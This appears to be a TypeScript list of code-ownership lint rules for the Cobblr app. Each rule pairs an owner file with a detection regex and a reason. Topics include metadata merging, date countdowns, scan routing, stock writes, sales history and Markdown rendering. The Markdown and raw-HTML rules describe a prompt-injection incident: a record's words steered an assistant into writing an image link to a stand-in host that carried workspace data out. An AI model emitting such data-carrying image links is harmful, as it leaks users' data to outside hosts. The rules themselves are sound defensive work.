    scope: ["modules/*/src/api/**/*.ts", "api/src/routes/**/*.ts"],
    // A metadata value assigned into an update patch other than the merge, or a
    // request body spread straight into an update's set.
    detect: /patch\.metadata\s*=(?!\s*platform\(\)\.db\.mergeJsonb)|\.set\(\s*\{\s*\.\.\.(patchRest|parsed\.data)\b|=\s*\{\s*\.\.\.(patchRest|parsed\.data)\b/,
    use:
      'wrap the update\'s set in withMetadataMerged(set, serverManagedNames) from "@cobblr/platform-contract/entity-metadata", ' +
      'or assign platform().db.mergeJsonb("metadata", fields)',
    except: {
      "modules/assets/src/api/sync-writer.ts": "a sync applies the remote record's whole state; replacing is how a key removed at the source goes",
      "modules/inventory/src/api/sync-writer.ts": "a sync applies the remote record's whole state; replacing is how a key removed at the source goes",
      "modules/machines/src/api/sync-writer.ts": "a sync applies the remote record's whole state; replacing is how a key removed at the source goes",
      "modules/core-locations/src/api/sync-writer.ts": "a sync applies the remote record's whole state; replacing is how a key removed at the source goes",
      "modules/core-scan/src/api/inbox/attach.ts": "builds a REQUEST body for the owning module's PATCH (which merges), holding only the keys the scan adds",
      "modules/digifab/src/families/printers/api/failure.ts": "a failure-detection config row with no custom-field bag; an upsert of plain columns",
    },
  },
  {
    kind: "owns",
    id: "web:metadata-edit-sends-changed-keys",
    what: "an edit to a record's custom fields sends only the keys it changes; the server merges them into the live row",
    why:
      "a detail page sent `{ metadata: { ...p.metadata, [name]: value } }` from the bag it had rendered, so an edit made before " +
      "the last one's refetch wrote the stale values back over it, even with the server merging (#3625)",
    owner: "packages/platform-contract/src/jsonb-merge.ts",
    scope: ["web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /\bmetadata:\s*\{\s*\.\.\./,
    use: "send `{ metadata: { [name]: value } }`; a null removes the key",
  },
  {
    kind: "owns",
    id: "integrations:outbound-connector-is-a-service",
    what: "registering an outbound connector (Slack, Discord, webhook, HTTP, any new one): registerOutboundConnector registers it for wires AND as one built-in service per action",
    why:
      "the connectors were services in everything but name, yet only a wire could reach them: Cobb and MCP could not see a Slack post, and nothing asked a person before one ran. " +
      "A connector registered straight with the kernel would slip back to that, visible to wires and invisible to everything else (services.md §12)",
    owner: "modules/core-integrations/src/services.ts",
    scope: ["modules/*/src/**/*.ts", "api/src/**/*.ts"],
    detect: /\bintegrations\.registerConnector\(/,
    use: "registerOutboundConnector(def) from modules/core-integrations/src/services.ts",
  },
  {
    kind: "owns",
    id: "dates:days-until-a-date",
    what: "how many days until (or since) a date: daysUntil / daysUntilField / countdownWords in @cobblr/platform-contract/day, fed the reader's day",
    why:
      "one Home page said a banana dated Sep 29 expired 'in 4d' (the attention list rounded an instant) and 'in 5 days' (Up next counted " +
      "calendar days), minutes apart, and the grocery wall and expiryState each had a third and fourth rule that changed their answer in " +
      "the evening (#3641). A clock difference is a fraction of a day, and every surface turned it into a number its own way",
    owner: "packages/platform-contract/src/day.ts",
    scope: ["web/src/pages/*.tsx", "web/src/components/*.tsx", "web/src/lib/*.ts", "api/src/routes/*.ts", "api/src/lib/*.ts", "modules/*/src/**/*.ts", "modules/*/src/**/*.tsx", "packages/platform-web/src/*.tsx", "packages/platform-contract/src/*.ts"],
    // A millisecond difference divided into days, in a file that talks about
    // expiry. Measured on the tree: four countdowns (all moved here) and the
    // cadence model's intervals, which are not a countdown.
    detect: /\/\s*(?:86_?400_?000|MS_PER_DAY|DAY_MS|ONE_DAY|DAY)\b/,
    // A countdown lives wherever a date is said to be due, not only where
    // food expires: the maintenance page divided milliseconds into days as
    // "overdue", out of this row's sight, and disagreed with the record (#3991).
    also: /expir|overdue|due (?:in|today|soon)/i,
    except: {
      "modules/core-cadence/src/model.ts": "the gap between two purchases in days (a rate), not a countdown to a date anybody reads",
      "modules/purchases/src/arrival-sweeper.ts": "two thresholds (how stale a parcel is, how long since it was last asked about) that decide whether to ask; no number reaches a person",
      "packages/platform-contract/src/every-surface-shows-one-countdown.test.ts": "rebuilds the two retired rules on purpose, to prove the grid can tell them from the calendar",
    },
    use: "daysUntilField(value, today) for a stored date, daysUntil(day, today) for a day, countdownWords(day, today, 'short' | 'long') for the words; today is dayHere() in the browser, the person's day (accounts.dayFor / the client's ?today) on the server",
  },
  {
    kind: "owns",
    id: "scan:an-items-destination",
    what:
      "where a scan item goes (or went): the card's resolver, scanDestination over the person-first candidates and the " +
      "workspace's menu. filingDestination on the server, scanRowState(...).destination / itemDestinationLabel in the web, " +
      "and a filed row's recorded filed_into",
    why:
      "the dashboard's scanner queue grouped a vinegar the card sent to Groceries under Inventory, so 'Add all 54 to Inventory' " +
      "would have filed it where nobody chose (#3618); Recently committed then read '→ Inventory · Groceries?' for bananas filed " +
      "into Groceries (#3620). Each reader of the raw top candidate had its own idea",
    owner: "modules/core-scan/src/services/destination.ts",
    scope: [
      "modules/core-scan/src/**/*.ts",
      "api/src/routes/quickstart.ts",
      "web/src/pages/Scan*.tsx",
      "web/src/pages/scan*.ts",
      "web/src/components/Scan*.tsx",
      "web/src/components/WhatToDoPanel.tsx",
      "web/src/components/TrackedMatchNudges.tsx",
    ],
    // The raw top candidate's table, read straight off the list or through a
    // cast. Reading what it NAMED, its fields, its category or its count is
    // not a destination read.
    detect: /(suggested_candidates|candidates|cands)\??\.?\[0\]\??\.(module|instance|label|bundle_external_id)\b|\[0\]\s*as\s*\{[^}]*\b(bundle_external_id|module|instance|label)\b/,
    use:
      "filingDestination(row, tables) (modules/core-scan/src/services/destination.ts) on the server; " +
      "scanRowState(row, viewer).destination or itemDestinationLabel / useItemDestinationLabel (web/src/lib/itemDestination.ts) in the web",
  },
  {
    kind: "owns",
    id: "scan:what-a-rebuy-updates",
    what:
      "whether filing a scan adds to a record the workspace already has, and which: scanMergeTarget in the contract, surfaced " +
      "as scanRowState(...).merge and scanDestination(...).updates, so the pill, +1 more and every door name one record",
    why:
      "the card said Inventory beside +1 more while Replaced wrote to the milk in Groceries, and the dashboard's Add all would " +
      "have made a second milk; each surface read the matchmaker's stamp its own way (#3707)",
    owner: "packages/platform-contract/src/scan-triage.ts",
    scope: [
      "modules/core-scan/src/**/*.ts",
      "api/src/routes/quickstart.ts",
      "web/src/pages/Scan*.tsx",
      "web/src/pages/scan*.ts",
      "web/src/components/*.tsx",
      "web/src/lib/*.ts",
    ],
    // The stamped match's identity, read straight off the row: which record
    // it is, its kind or its table. Its title and picture are display.
    detect: /tracked_match(\s+as\s+[^)]*\))?\??\.(id|kind|instance)\b|scanTrackedMatch\([^)]*\)\??\.(id|kind|instance)\b/,
    use:
      "scanRowState(row, viewer).merge or scanDestination(row, ctx).updates (the contract's scanMergeTarget); " +
      "filingDestination(row, tables).updates on the server; scanDeclinesRecord for a door that finds matches live",
  },
  {
    kind: "owns",
    id: "scan:what-a-scan-matches",
    what:
      "the record a scan already matches, derived one way: trackedMatchStamp over findTracked asked through matchQuery " +
      "(the person's name first), stamped on the row by the matcher, a rename, or File everything for a row never asked",
    why:
      "the card read the match stamped under the model's name while File everything asked findTracked live under the " +
      "person's, so a renamed book was +1 on its card and Filed as new in the plan (#3726)",
    owner: "modules/core-scan/src/services/tracked-stamp.ts",
    scope: ["modules/core-scan/src/**/*.ts"],
    // A hand-built matcher query (an object literal straight into findTracked)
    // or a hand-built stamp.
    detect: /findTracked\(\s*[^,()]+,\s*\{|\btracked_match:\s*\{/,
    use:
      "findTracked(orgId, matchQuery(row, fields, category)) and trackedMatchStamp(...) or restampTrackedMatch(...) " +
      "(modules/core-scan/src/services/tracked-stamp.ts); read a row's match through scanRebuy in the contract",
    except: {
      "modules/core-scan/src/services/file-through-confirm.test.ts": "a fixture: the stamp as the matcher writes it, to test a door that reads it",
      "modules/core-scan/src/services/reroute-keyword-rows.test.ts": "a fixture: the stamp as the matcher writes it, to test that the re-route pass keeps a row on its record's list",
    },
  },
  {
    id: "activity:actor-and-via",
    kind: "owns",
    what: "Who made an activity row and how (the person, Automation or Cobblr, and the token / MCP / assistant / automation chip).",
    why: "The dashboard feed rendered the actor itself and showed no token, while the Activity page named it; the owner had been told the feed shows both, and rows with no user read \"someone\" (#3833).",
    owner: "web/src/lib/activity-words.ts",
    scope: ["web/src/pages/Dashboard.tsx", "web/src/pages/ActivityPage.tsx"],
    detect: /\.token\??\.name\b|actor\??\.display_name\s*\?\?|"someone"/,
    use: "Render the actor cell with <ActorVia> / <GroupActorVia> (web/src/components/ActorVia.tsx), whose words are actorWords / viaWords in activity-words.ts.",
  },
  {
    id: "lists:ticked-rows",
    kind: "owns",
    what: "The rows ticked on a list with a selection bar: kept for the tab through a reload, keyed by the page and its filters, dropped when the row is gone, cleared by × or a finished bulk action with Undo ticking them again.",
    why: "Every list kept its ticks in component state, so a refresh unticked the eleven inbox items a person had just asked Cobb about (#4587).",
    owner: "packages/platform-web/src/ticked-rows.ts",
    scope: ["web/src/pages/*.tsx", "modules/*/src/ui/*.tsx"],
    detect: /\[selected, setSelected\]\s*=\s*useState<Set<string>>/,
    also: /<BulkActionBar\b/,
    use: "const [selected, setSelected, clearTicks] = useTickedRows(loaded ? ids : null) from @cobblr/platform-web; call clearTicks() when a bulk action finishes and hand what it returns to that action's Undo.",
  },
  {
    id: "markdown:render",
    kind: "owns",
    what: "Rendering Markdown as elements (react-markdown), loaded the first time a Markdown block is drawn.",
    why: "Seven surfaces imported react-markdown directly, so the renderer and its parser rode in every first page load whether or not a page drew any Markdown (#4945); and the one seam is where every picture is guarded, so a reply steered by a record's words never fetches an image from elsewhere with the workspace's data in its address (#4115, security).",
    owner: "packages/platform-web/src/markdown-render.tsx",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /^import (?!type\b)[^;]*from "react-markdown"/,
    use: "Render through <MarkdownText> (or <Markdown> for the styled block) from @cobblr/platform-web; it loads the renderer on first use and shows the words meanwhile.",
    except: {
      "web/src/components/ChatRefChip.test.tsx": "a test rendering the chips with the renderer itself, synchronously, to read the links it draws",
      "web/src/components/PayloadView.render.test.tsx": "a test rendering the renderer itself, synchronously, to read what it draws",
      "web/src/lib/every-record-cobb-names-is-a-chip-that-opens-it.test.tsx": "a test rendering the chips with the renderer itself, synchronously, to read the links it draws",
    },
  },
  {
    id: "markdown:any-parser",
    kind: "owns",
    what: "Turning Markdown into elements or HTML, with any library.",
    why: "Markdown drawn around the one seam draws pictures unguarded: an assistant's answer steered by a record's words wrote ![](https://somewhere/?d=<what it read>) and the browser sent the data out with no click (#4115, security).",
    owner: "packages/platform-web/src/markdown-render.tsx",
    scope: ["web/src/**/*.ts", "web/src/**/*.tsx", "packages/*/src/**/*.ts", "packages/*/src/**/*.tsx", "modules/*/src/**/*.ts", "modules/*/src/**/*.tsx"],
    detect: /^import (?!type\b)[^;]*from "(?:marked|markdown-it|remark[\w-]*|micromark[\w-]*|rehype-raw|showdown|snarkdown|commonmark|markdown-to-jsx)"/,
    use: "Render through <MarkdownText> (or <Markdown>) from @cobblr/platform-web: its one renderer draws only this app's own pictures.",
  },
  {
    id: "html:raw",
    kind: "owns",
    what: "Putting a string into the page as HTML.",
    why: "HTML set from a string draws whatever it holds, pictures that fetch and links that hide where they go, around the one Markdown seam that guards them; a record's words or an assistant's answer must never reach the page that way (#4115, security).",
    owner: "packages/platform-web/src/markdown-render.tsx",
    scope: ["web/src/**/*.tsx", "packages/*/src/**/*.tsx", "modules/*/src/**/*.tsx"],
    detect: /dangerouslySetInnerHTML/,
    use: "Render text as text, or Markdown through <MarkdownText> from @cobblr/platform-web; a file that must set HTML says why with // capability-except html:raw: <why>.",
  },
  {
    id: "scanner:decode",
    kind: "owns",
    what: "Decoding barcodes from camera frames with ZXing (about 120 KB gzipped).",
    why: "The decoder shared a file with the camera helpers the app shell uses, so every first page load downloaded it (#4945).",
    owner: "web/src/lib/barcodeDecode.ts",
    scope: ["web/src/**/*.{ts,tsx}", "packages/platform-web/src/**/*.{ts,tsx}"],
    detect: /^import (?!type\b)[^;]*from "@zxing\//,
    use: "Import the decoder from web/src/lib/barcodeDecode.ts, statically only from a screen that reads codes, and with import() from anything the shell can load.",
  },
  {
    id: "camera:torch-on",
    kind: "owns",
    what: "Turning the camera light ON: the one rule for who may (the flashlight button always; the automatic assist only when the person switched Auto light on; a remembered flashlight), with the per-device choices.",
    why: "Auto light started ON on every camera open and forgot being turned off, so the light kept coming on for someone who did not want it, after a booth fix that only narrowed when it fired (#3933).",
    owner: "web/src/lib/cameraLight.ts",
    scope: ["web/src/pages/ScanCameraPage.tsx", "web/src/components/CameraCaptureSheet.tsx"],
    // Any setTorch whose "on" argument is not a literal false.
    detect: /\bsetTorch\((?![^,()]*,\s*false\s*\))/,
    use: "Turn the light on through applyLight(track, source, on) in web/src/lib/cameraLight.ts; setTorch(track, false) to put it out stays allowed anywhere.",
  },
  {
    id: "inventory:count-derived-row",
    kind: "owns",
    what: "Redrawing a stock row after its count moves: Available, on hand and low, derived the way the list endpoint derives them (withCount), and Available read one way (availableOnHand).",
    why: "The row stepper moved the count and available_qty by hand and left on_hand behind, so the table's Available (read through on hand) stayed put after −1 until a reload (#4001).",
    owner: "modules/inventory/src/stock-derived.ts",
    scope: ["modules/inventory/src/ui/**/*.tsx", "web/src/components/**/*.tsx", "web/src/features/**/*.tsx"],
    // A cached row's available figure written by hand, or Available re-derived
    // from on_hand beside the shared reader.
    detect: /\bavailable_qty:\s*(?:Number\(|[\w.]+\s*[-+])|available_qty\s*\+\s*\(\s*[\w.]*on_hand/,
    use: "Patch the cached row with withCount(row, newQty) and show Available with availableOnHand(row), both from modules/inventory/src/stock-derived.ts (exported through @cobblr/inventory/ui).",
  },
  {
    id: "locations:name-range",
    kind: "owns",
    what: 'Reading a name as a run of places ("Drawer 1-3" is Drawer 1, Drawer 2 and Drawer 3), for every form that makes places.',
    why: "The list's New location form expanded \"Drawer 1-3\" into three drawers while the floor plan's made one location literally named \"Drawer 1-3\" filling the whole face (#3986).",
    owner: "web/src/lib/nameRange.ts",
    scope: ["web/src/pages/**/*.tsx", "web/src/components/**/*.tsx"],
    // A hand-written range pattern: digits, a dash, digits.
    detect: /\(\\d\+\)\\s\*\[-–\]/,
    use: "parseRange(name) from web/src/lib/nameRange.ts.",
  },
  {
    id: "floorplan:metadata-writes",
    kind: "owns",
    what: "Writing a location's or a thing's floor plan blob: its spot on a plan (withRect), its own layout (withBound; a container's goes to its face), its decoration (withDecor), each keeping the rest of the metadata.",
    why: "saveBound replaced the whole metadata with the bound, so setting a placed toolbox's face took it off the garage, and a footprint write stretched the drawer face it shared a w × d with (#3986).",
    owner: "web/src/lib/floorplanGeometry.ts",
    scope: [
      "web/src/components/FloorPlan.tsx",
      "web/src/components/LocationFloorPlanTab.tsx",
      "web/src/components/placeItems/PlaceItemsView.tsx",
      "web/src/pages/PlaceItemsPage.tsx",
      "web/src/pages/LocationsPage.tsx",
      "web/src/pages/LocationDetailPage.tsx",
    ],
    // A blob written by hand: `floorplan: <value>` in an object, or an
    // assignment to `.floorplan`.
    detect: /\bfloorplan\s*:\s*[\w{[]|\.floorplan\s*=[^=]/,
    use: "withRect(metadata, rect, { keepFace }), withBound(metadata, bound, kind) or withDecor(metadata, patch) from web/src/lib/floorplanGeometry.ts.",
  },
  {
    id: "nav:hide-says-where-it-went",
    kind: "owns",
    what: "Hiding an entry from this sidebar (or showing it again), which the first time says the app is in ⊞ More apps.",
    why: "Hiding an app took it out of the nav with nothing saying where it went; the owner had to be told the way back existed (#3883).",
    owner: "web/src/lib/moreApps.ts",
    scope: ["web/src/components/**/*.tsx", "web/src/pages/**/*.tsx"],
    detect: /\btoggleNavHidden\(/,
    use: "const toggleHidden = useToggleNavHidden() from web/src/lib/moreApps.ts; toggleHidden(slug, name).",
  },
  {
    id: "discord:connect-door",
    kind: "owns",
    what: "Asking whether this person can connect Discord here: useDiscordStatus (web/src/lib/useDiscordStatus.ts) read through discordConnectable / doorLeadsSomewhere (web/src/lib/discord-connect.ts), which every Connect Discord door calls before it draws.",
    why:
      "each door read the status its own way, and three never read it at all, so a server with no Discord app or no bot " +
      "offered a connect in five places that could only end on a page saying Discord is not set up (#4144)",
    owner: "web/src/lib/useDiscordStatus.ts",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts"],
    detect: /\bmeDiscordStatus\(/,
    use: "const discord = useDiscordStatus(); then discordConnectable(discord.data), or doorLeadsSomewhere(to, discord.data) for a link that may be the connect door.",
  },
  {
    id: "purchases:order-total",
    kind: "owns",
    what: "What an order cost, for any spend figure: the stated total, else its lines plus shipping, as `total` from orderTotal in modules/purchases/src/order-total.ts.",
    why:
      "every spend figure summed total_cost, which only a receipt or a typed total fills, so a hand-entered order and every past " +
      "purchase filled in line by line counted as nothing spent",
    owner: "modules/purchases/src/order-total.ts",
    scope: ["modules/*/src/**/*.ts", "modules/*/src/**/*.tsx", "web/src/**/*.tsx", "web/src/**/*.ts"],
    detect: /sum\(\s*\w+\.total_cost|\+\s*Number\(\s*\w+\??\.total_cost|money\(\s*\w+\??\.total_cost/,
    use: "Read `total` (served beside total_cost on orders and vendor orders); in SQL, orderTotal(alias) from modules/purchases/src/order-total.ts.",
  },
  {
    id: "inventory:stock-moved",
    kind: "owns",
    what: "What follows a change to a part's count: the statement line, inventory.stock.changed, and inventory.stock.low on a decrease, through stockMoved in modules/inventory/src/api/stock-moved.ts.",
    why:
      "five doors changed a count and each ran its own subset of what follows: an edit of the record (and so Cobb's update) ran none, " +
      "so a count typed down past the minimum never reached the running-low list or a draft order, and a recount left no statement line",
    owner: "modules/inventory/src/api/stock-moved.ts",
    scope: ["modules/inventory/src/**/*.ts"],
    detect: /(?:emit\(\s*|keepEvent\([^;]*?,\s*)["'`]inventory\.stock\.(changed|low)["'`]/,
    use: "await stockMoved(db, orgId, { partId, delta, newQty, minQty, reason, ledger }) from modules/inventory/src/api/stock-moved.ts.",
    except: {
      "modules/inventory/src/api/target-lines.ts": "a holding moved between places; the count did not change (delta 0), so there is nothing to ledger or check",
    },
  },
  {
    kind: "owns",
    id: "inventory:a-count-is-written-by-the-stock-path",
    what: "writing a part's count (`.set({ qty: ... })` on inventory_parts): stockDeltaIn / withBatchesIn in modules/inventory/src/api/action-handlers.ts, which lock the row, floor the change, write the lots and the ledger line together; set-to and move-between-places are modes of it (setTo, moveStockIn)",
    why:
      "stock was written in a dozen places and only one was right: a recount wrote 'minus 2' for a count that went 7 to 8, a move was two " +
      "separate commits that could make 20 units from 12, and a consumed reservation wrote a line for stock that never existed (#9990)",
    owner: "modules/inventory/src/api/action-handlers.ts",
    scope: ["modules/inventory/src/**/*.ts"],
    detect: /\.set\(\s*\{\s*qty\s*:/,
    use: "withBatches / withBatchesIn (a change by, a set to via setTo) or moveStockIn (between two places) from modules/inventory/src/api/action-handlers.ts; do not add a writer.",
    except: {
      "modules/inventory/src/api/assembly-finish.ts": "an assembly's accepted units move in one transaction with their work order; moves to the one path when assembly takes lots (#9990 follow-up)",
      "modules/inventory/src/api/kits.ts": "a kit's parts and its output move together in one transaction; moves to the one path with its lots (#9990 follow-up)",
      "modules/inventory/src/api/package-receiving.ts": "a received package adds to its record in the receiving transaction; moves to the one path with the receipt outbox (#9990 follow-up)",
      "modules/inventory/src/api/paste-use.ts": "a paste draw in millilitres keeps the opened jar's clock in its own transaction (#9990 follow-up)",
      "modules/inventory/src/api/stock-shapes.ts": "a change of stock shape rewrites the count and unit together by conversion; not a stock move (#9990 follow-up)",
    },
  },
  {
    kind: "owns",
    id: "inventory:another-module-writes-stock-with-a-key",
    what: "another module changing a part's count: stockWrite in packages/platform-contract/src/stock-write.ts, whose type requires an operationKey, an operationId, or a once-per-source key",
    why:
      "a stock write that cannot tell its second ask from a new one puts stock on the shelf, or takes it off, twice: cancelling an order " +
      "gave its parts back again after a restart, and a build took its parts with nothing recording the build (#9990)",
    owner: "packages/platform-contract/src/stock-write.ts",
    scope: ["modules/*/src/**/*.ts"],
    detect: /actions\.invoke\(\s*["'`]inventory:adjust-stock["'`]/,
    use: "await stockWrite({ orgId, userId, event, args, key }) from @cobblr/platform-contract/stock-write; the key is part of the type.",
    except: {
      "modules/inventory/src/api/list-restock.ts": "inventory's own wire for a ticked list line: once per line, and its take-back is judged on the ledger inside the stock transaction",
    },
  },
  {
    kind: "owns",
    id: "sales:an-order-change-is-written-down",
    what: "writing to a sales order's timeline: orderHappened in modules/sales/src/history.ts, which also writes the workspace log and the status_changed event",
    why:
      "each door wrote what it remembered: Fulfill and Ship moved the status with no event and no log entry, and a line change left no trace (#4115)",
    owner: "modules/sales/src/history.ts",
    scope: ["modules/sales/src/**/*.ts"],
    detect: /insertInto\(\s*["']sales_order_history["']|insert\s+into\s+sales_order_history/i,
    use: "orderHappened(db, orgId, orderId, { kind, ... }) from modules/sales/src/history.ts",
  },
  {
    kind: "owns",
    id: "sales:an-order-line-is-written-down",
    what: "adding or removing a line on a sales order: addLine / removeLine (and changeLine) in modules/sales/src/order-lines.ts",
    why: "the routes and the actions each inserted and deleted lines directly, so no line change reached the order's timeline or the log (#4115)",
    owner: "modules/sales/src/order-lines.ts",
    scope: ["modules/sales/src/**/*.ts"],
    detect: /(?:insertInto|deleteFrom)\(\s*["']sales_order_items["']|(?:insert\s+into|delete\s+from)\s+sales_order_items/i,
    use: "addLine / changeLine / removeLine from modules/sales/src/order-lines.ts",
  },
  {
    kind: "owns",
    id: "sales:an-order-is-cancelled-one-way",
    what: "setting a sales order to cancelled: cancelOrder in modules/sales/src/cancel.ts, which puts back what Fulfill took (or asks whether a shipped order came back) and writes it down",
    why: "the status list set cancelled directly, so a cancelled order kept the stock it had taken for a sale that never happened (#4115)",
    owner: "modules/sales/src/cancel.ts",
    scope: ["modules/sales/src/**/*.ts"],
    detect: /status:\s*["']cancelled["']/,
    use: "cancelOrder(db, orgId, userId, orderId, { returned? }) from modules/sales/src/cancel.ts",
  },
  {
    kind: "owns",
    id: "tags:every-tag-write",
    what: "writing a tag or putting one on or off a record: createTag / ensureTag / updateTag / deleteTag / attachTag / detachTag / mergeTag in modules/core-tags/src/tag-writes.ts",
    why:
      "the routes and the actions each had their own copy, so a rename onto a taken name answered 500, two attaches of one new tag raced " +
      "into a 500, and only a new tag ever reached the activity log (#4115)",
    owner: "modules/core-tags/src/tag-writes.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /(?:insertInto|updateTable|deleteFrom)\(\s*["']core_tags_|\b(?:insert\s+into|update|delete\s+from)\s+core_tags_/i,
    use: "the matching function from modules/core-tags/src/tag-writes.ts (another module: the core-tags actions, or platform().tags for a bulk writer)",
    except: {
      "api/src/index.ts":
        "platform().tags, the in-process seam for bulk writers (a sheet import, a sync) that cannot import a module; they write their own " +
        "activity entry for the batch rather than one per tag",
      "api/src/platform/rehome-instance.ts": "a one-off move of assignments between kinds, not a tag change anyone made",
    },
  },
  {
    kind: "owns",
    id: "web:a-module-page-talks-to-its-workspace",
    what: "a module or platform-web page's request to /api/v1/orgs/<slug>/...: workspaceFetch in packages/platform-web/src/acting-role.ts",
    why:
      "the contents panel sent a bare fetch, so a guest's record page asked for what sits inside it and the server refused it on " +
      "every guest visit, while every other client already left a refused read unsent (#5992)",
    owner: "packages/platform-web/src/acting-role.ts",
    scope: ["packages/platform-web/src/**/*.ts", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.ts", "modules/*/src/ui/**/*.tsx"],
    detect: /(?<![\w.])fetch\(\s*[`"']\/api\/v1\/orgs\//,
    use: "workspaceFetch(url, init) from @cobblr/platform-web (a guest's refused read never leaves the page; a refused write offers its remedy)",
    except: {
      "packages/platform-web/src/upload-client.ts":
        "a best-effort report that an upload's connection dropped, sent in the background: no remedy sheet over it, and a guest never sends it",
    },
  },
  {
    kind: "owns",
    id: "units:an-amount-on-screen-says-its-unit",
    what: "an amount with its unit drawn on a page: useUnits().format(qty, unit) from @cobblr/platform-web, which resolves the unit against the workspace's vocabulary",
    why:
      "quantityWithUnit(qty, unit) without the resolved unit pluralises a symbol as a word, so the stocktake sheet read \"8.4 ms\" and \"3 eaches\", " +
      "and the stocktake history dropped the unit altogether (#6036)",
    owner: "packages/platform-web/src/units.ts",
    scope: ["web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx", "packages/platform-web/src/**/*.tsx"],
    // Called with only the number and the raw unit: nothing resolved it.
    detect: /\bquantityWithUnit\(\s*[^,()]+(?:\([^()]*\))?[^,()]*,\s*[^,()]+(?:\([^()]*\))?[^,()]*\)/,
    use: "const units = useUnits(); units.format(qty, unit) (or units.unit(unit) for the unit alone)",
  },
  {
    kind: "owns",
    id: "units:a-scanned-amount-says-its-unit",
    what: "an amount of something you already have, drawn by the scanner (its match, its count, the inbox row): useMatchAmount(unit) in web/src/lib/useMatchAmount.ts",
    why:
      "a plank kept in metres scanned as \"×8.4\", \"You have 8.4 → 9.4\" and \"+1 more\", read as a count of eight planks (#6047), the scanner's " +
      "half of units:an-amount-on-screen-says-its-unit",
    owner: "web/src/lib/useMatchAmount.ts",
    scope: ["web/src/components/Scan*.tsx", "web/src/components/TrackedMatch*.tsx", "web/src/pages/Scan*.tsx"],
    // A held or counted amount drawn as a bare number.
    detect: /×\{[^}]*\bqty\b|You have \{(?:have|[\w.]*qty)\}|\(was \{have\}\)|\$\{rowHave\} →/,
    use: "const { amount, held } = useMatchAmount(match.unit); held(qty) on a title (\"8.4 m\" / \"×3\"), amount(n) in a sentence",
  },
  {
    kind: "owns",
    id: "ui:the-chosen-tile",
    what: "how a chosen tile in a picker or photo grid looks (the photo in use, the current pick): SelectableTile in packages/platform-web/src/SelectableTile.tsx",
    why:
      "the record's photo search drew the AI's pick with a border and ring of its own and the photo in use not at all, while the scan " +
      "inbox outlined it; the owner asked for the chosen tile to look the same everywhere (#4515)",
    owner: "packages/platform-web/src/SelectableTile.tsx",
    scope: ["web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx", "packages/platform-web/src/**/*.tsx"],
    // A selected-state outline or ring drawn by hand, not a focus ring.
    detect: /(?<![:\w-])(?:outline|ring)-2\b[^"'`]*?(?<![:\w-])(?:outline|ring)-(?:accent|cobble-\d+)\b/,
    // Only where pictures are drawn: a grid you pick a picture from.
    also: /<img\b|<EntityPhoto\b|<EntityThumb\b/,
    use: "<SelectableTile selected={…} topLeft={…}> from @cobblr/platform-web (badges in its corner slots)",
    except: {
      "web/src/features/digifab/fleet.tsx": "a printer card under a file being dragged onto it: a drop target, not a choice",
      "web/src/pages/ViewsPage.tsx": "a card lifted while it is being dragged, not a choice",
      "packages/platform-web/src/EntityThumb.tsx": "a suggested photo not yet accepted, drawn dashed so it never reads as chosen",
    },
  },
  {
    kind: "owns",
    id: "files:a-zip-read-from-disk",
    what: "opening a zip that lies on disk (an upload, a stored file): zipOnDisk in packages/platform-contract/src/zip-on-disk.ts, read with unzipper.Open.custom",
    why:
      "unzipper's Open.file opens the file again for every entry on a stream with no error listener; a backup restore whose " +
      "temporary upload was removed mid-read threw an unhandled ENOENT and took the whole api down mid-suite (#8957)",
    owner: "packages/platform-contract/src/zip-on-disk.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts", "packages/*/src/**/*.ts"],
    detect: /\bOpen\.file\s*\(/,
    use: "const zip = await zipOnDisk(path); try { await unzipper.Open.custom(zip.source) … } finally { await zip.close(); }",
  },
  {
    kind: "owns",
    id: "assistant:a-command-reads-a-whole-list",
    what: "the lists a command with no AI reads, page by page to the end or to a stated ceiling: readerOf in modules/core-ai/src/command-reader.ts",
    why:
      "\"delete duplicates\", sorting and moving between lists each asked list_records for 500 records, got one page of 50 and offered " +
      "a plan over it as the whole list (#10309)",
    owner: "modules/core-ai/src/command-reader.ts",
    scope: ["modules/core-ai/src/*.ts", "modules/*/src/commands.ts", "modules/inventory/src/stock-change.ts"],
    // The list tool called by hand, or a list address read with get: one page either way.
    detect: /getTool\(\s*["'`]list_records["'`]\s*\)|\bread\.get\([^)]*[?&]limit=/,
    use: "read.list(kind), or read.listAt(path, noun) for a list address of the module's own; a list with whole: false has no items, only some",
  },
];
